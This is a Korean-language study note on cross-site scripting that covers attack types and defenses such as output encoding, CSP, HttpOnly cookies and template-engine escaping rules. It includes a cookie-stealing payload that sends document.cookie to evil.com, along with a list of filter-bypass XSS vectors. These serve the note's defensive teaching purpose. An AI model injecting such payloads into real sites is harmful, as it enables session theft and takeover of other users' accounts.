---
layout: default
title: XSS(Cross-Site Scripting) 정리
description: XSS의 종류, 공격 예시, 출력 컨텍스트별 방어법과 JSP·Thymeleaf·React에서의 주의점
---

# XSS (Cross-Site Scripting) 정리

> 공격자가 만든 스크립트가 **다른 사용자의 브라우저에서 실행**되게 만드는 공격.
> 서버가 아니라 **사용자(브라우저)** 가 피해를 입는다는 점이 핵심.

---

## 1. XSS란?

웹 페이지는 서버가 내려준 HTML을 브라우저가 해석해서 그린다.
이때 사용자가 입력한 값이 **HTML·JavaScript 코드로 해석**되면, 공격자가 심은 스크립트가 그 페이지를 보는 모든 사람의 브라우저에서 실행된다.

```html
<!-- 게시글 제목에 이렇게 입력했다면 -->
<script>location.href='https://evil.com/?c='+document.cookie</script>

<!-- 서버가 그대로 출력하면 -->
<h1><script>location.href='https://evil.com/?c='+document.cookie</script></h1>
```

→ 이 글을 연 사람의 쿠키(세션 ID)가 공격자 서버로 전송된다.

### 무엇을 할 수 있나?

| 피해 | 설명 |
| --- | --- |
| 세션 탈취 | `document.cookie`로 세션 ID를 빼내서 로그인 상태를 가로챔 |
| 사용자 권한으로 요청 | 피해자 브라우저에서 글 작성·삭제, 비밀번호 변경 요청 등 |
| 화면 위조 / 피싱 | 가짜 로그인 폼을 띄워 아이디·비밀번호 수집 |
| 키 입력 수집 | 키 이벤트를 가로채 입력 내용 전송 |
| 악성 사이트 이동 | 강제 리다이렉트 |

---

## 2. XSS의 종류

| 종류 | 스크립트가 어디 있나 | 예시 |
| --- | --- | --- |
| **Stored (저장형)** | **DB에 저장**되어 있다가 조회할 때 실행 | 게시글, 댓글, 프로필 |
| **Reflected (반사형)** | 요청 값이 응답에 **그대로 되돌아와** 실행 | 검색어, 에러 메시지 |
| **DOM-based** | 서버를 거치지 않고 **프론트 JS가 DOM에 넣을 때** 실행 | `location.hash`를 `innerHTML`에 넣기 |

### Stored XSS

가장 위험하다. 한 번 저장되면 **그 글을 보는 모든 사용자**가 피해를 입는다.
게시판, 댓글, 에디터(HTML 저장) 기능이 주요 대상.

### Reflected XSS

```
https://site.com/search?q=<script>alert(1)</script>
```

```jsp
<p>"${param.q}" 검색 결과</p>   <!-- 그대로 출력되면 실행됨 -->
```

공격자가 이런 링크를 메일·메신저로 보내서 클릭하게 만드는 방식.

### DOM-based XSS

```javascript
// URL: https://site.com/#<img src=x onerror=alert(1)>
document.getElementById('msg').innerHTML = decodeURIComponent(location.hash.slice(1));
```

서버 로그에도 안 남고, 서버 쪽 필터로는 막을 수 없다. **프론트 코드에서 막아야 한다.**

---

## 3. `<script>`만 막으면 될까? → 아니다

`<script>` 태그를 필터링해도 실행 방법은 많다.

```html
<img src="x" onerror="alert(1)">
<svg onload="alert(1)">
<a href="javascript:alert(1)">클릭</a>
<body onload="alert(1)">
<iframe src="javascript:alert(1)">
<div style="background:url(javascript:alert(1))">   <!-- 구형 브라우저 -->
<ScRiPt>alert(1)</ScRiPt>                          <!-- 대소문자 우회 -->
<scr<script>ipt>alert(1)</script>                  <!-- 한 번만 제거하는 필터 우회 -->
```

→ **"위험한 걸 찾아서 지우는" 블랙리스트 방식은 언젠가 뚫린다.**
기본 방어는 **출력할 때 인코딩(escape)** 하는 것이다.

---

## 4. 방어 방법

### 4-1. 출력 인코딩 (가장 중요)

사용자 입력을 화면에 출력할 때, HTML 특수문자를 **문자 그대로 보이도록** 바꾼다.

| 원래 문자 | 변환 |
| --- | --- |
| `<` | `&lt;` |
| `>` | `&gt;` |
| `&` | `&amp;` |
| `"` | `&quot;` |
| `'` | `&#x27;` |

```html
<!-- 인코딩 후: 브라우저는 태그가 아니라 글자로 보여줌 -->
<h1>&lt;script&gt;alert(1)&lt;/script&gt;</h1>
```

### 4-2. 출력 위치(컨텍스트)마다 인코딩 방식이 다르다

같은 값이라도 **어디에 출력하느냐**에 따라 필요한 처리가 다르다.

| 출력 위치 | 예시 | 주의점 |
| --- | --- | --- |
| HTML 본문 | `<p>${값}</p>` | HTML 인코딩 |
| HTML 속성 | `<input value="${값}">` | HTML 인코딩 + **속성값은 반드시 따옴표로 감싸기** |
| JavaScript 안 | `<script>var a = '${값}';</script>` | HTML 인코딩으로는 부족. JS 문자열 escape 필요. 가능하면 **JS 안에 직접 출력하지 말기** |
| URL | `<a href="${값}">` | `javascript:` 스킴 차단, `http/https`만 허용 + URL 인코딩 |
| CSS | `<div style="${값}">` | 사용자 입력을 CSS에 넣지 않는 게 최선 |

> JS에 서버 값을 넘겨야 한다면, `data-*` 속성에 HTML 인코딩해서 넣고 JS에서 읽는 방식이 안전하다.
>
> ```html
> <div id="user" data-name="${fn:escapeXml(name)}"></div>
> <script>const name = document.getElementById('user').dataset.name;</script>
> ```

### 4-3. 입력 검증

- 출력 인코딩의 **보조 수단**. 이것만으로는 부족하다.
- 형식이 정해진 값은 서버에서 엄격히 검사: 숫자, 날짜, 이메일, 전화번호, 코드값(`P`/`K` 등)
- **클라이언트(JS) 검사는 우회 가능** → 반드시 서버(Controller/Service)에서 검사

### 4-4. 쿠키 보호: HttpOnly

```
Set-Cookie: JSESSIONID=abc123; HttpOnly; Secure; SameSite=Lax
```

- `HttpOnly`: JS의 `document.cookie`로 쿠키를 못 읽게 함 → 세션 탈취 피해 감소
- XSS 자체를 막는 건 아니지만, **피해 범위를 줄여준다.**

### 4-5. CSP (Content Security Policy)

브라우저에게 "이 출처의 스크립트만 실행해"라고 알려주는 응답 헤더.

```
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'
```

- 인라인 스크립트(`<script>...</script>`, `onclick=""`)와 외부 출처 스크립트 실행을 막을 수 있음
- XSS가 뚫려도 실행을 막는 **마지막 방어선**
- 레거시(JSP에 인라인 스크립트가 많은 환경)에선 바로 적용하기 어려움 → `Content-Security-Policy-Report-Only`로 먼저 모니터링

### 4-6. 필터(Lucy 등)의 위치

- 요청 파라미터의 `<`, `>` 등을 일괄 변환하는 **서블릿 필터** 방식 (예: 네이버 `lucy-xss-servlet-filter`)
- 장점: 기존 코드 수정 없이 한 번에 적용
- 한계
  - **JSON 요청 body**(`@RequestBody`)에는 기본 적용이 안 됨
  - 입력 시점에 변환하니 DB에 `&lt;`가 저장됨 → 다른 시스템·API에서 쓸 때 깨짐
  - DOM-based XSS는 못 막음
- → 필터를 써도 **출력 인코딩(`c:out` 등)은 계속 지키는 것**이 원칙

---

## 5. 기술별 주의점

### JSP

| 방식 | escape 여부 |
| --- | --- |
| `${값}` (EL) | ❌ **escape 안 함** |
| `<c:out value="${값}"/>` | ✅ escape (`escapeXml="true"`가 기본값) |
| `${fn:escapeXml(값)}` | ✅ escape (속성값 안에 쓰기 편함) |
| `<%= 값 %>` | ❌ escape 안 함 |

```jsp
<p><c:out value="${board.title}"/></p>
<input type="text" value="${fn:escapeXml(board.title)}">
```

> **EL 대신 `c:out`을 쓰는 이유가 바로 HTML escape 때문.**

### Thymeleaf

| 방식 | escape 여부 |
| --- | --- |
| `th:text` | ✅ escape |
| `th:utext` | ❌ escape 안 함 (unescaped text) |
| `[[${값}]]` | ✅ escape |
| `[(${값})]` | ❌ escape 안 함 |

### JavaScript (프론트)

| 방식 | 안전 여부 |
| --- | --- |
| `el.textContent = 값` | ✅ 텍스트로만 들어감 |
| `el.innerHTML = 값` | ❌ HTML로 해석 |
| jQuery `.text(값)` | ✅ |
| jQuery `.html(값)`, `$(값)` | ❌ |
| `eval(값)`, `setTimeout(문자열)` | ❌ 절대 사용 금지 |

### React / Vue

- React `{값}`, Vue `{{ 값 }}` → 기본적으로 escape ✅
- React `dangerouslySetInnerHTML`, Vue `v-html` → escape 안 함 ❌
- `<a href={값}>`에 `javascript:` URL이 들어가는 건 자동으로 막아주지 않을 수 있으니 별도 검사

---

## 6. 예외: HTML을 그대로 보여줘야 할 때

웹 에디터(스마트에디터 등)처럼 **사용자가 작성한 HTML을 그대로 렌더링해야 하는 경우**는
escape하면 서식이 다 깨지기 때문에, 위 방법만으로는 해결이 안 된다.
→ **화이트리스트 기반 HTML Sanitizer**가 필요하다.

👉 [에디터 HTML 저장과 XSS](에디터%20HTML%20저장과%20XSS.html)

---

## 7. 체크리스트

- [ ] 사용자 입력을 출력하는 모든 곳에서 escape 하고 있는가? (JSP는 `c:out` / `fn:escapeXml`)
- [ ] HTML 속성값을 따옴표로 감싸고 있는가?
- [ ] `<script>` 안에 서버 값을 직접 출력하고 있지 않은가?
- [ ] `href`, `src`에 사용자 입력이 들어갈 때 `javascript:`를 막고 있는가?
- [ ] 프론트에서 `innerHTML`, `.html()`, `v-html` 등에 사용자 입력을 넣고 있지 않은가?
- [ ] 세션 쿠키에 `HttpOnly`가 설정되어 있는가?
- [ ] 에디터 HTML은 Sanitizer로 정제하고 있는가?
- [ ] 필터만 믿고 출력 인코딩을 빼먹지 않았는가?
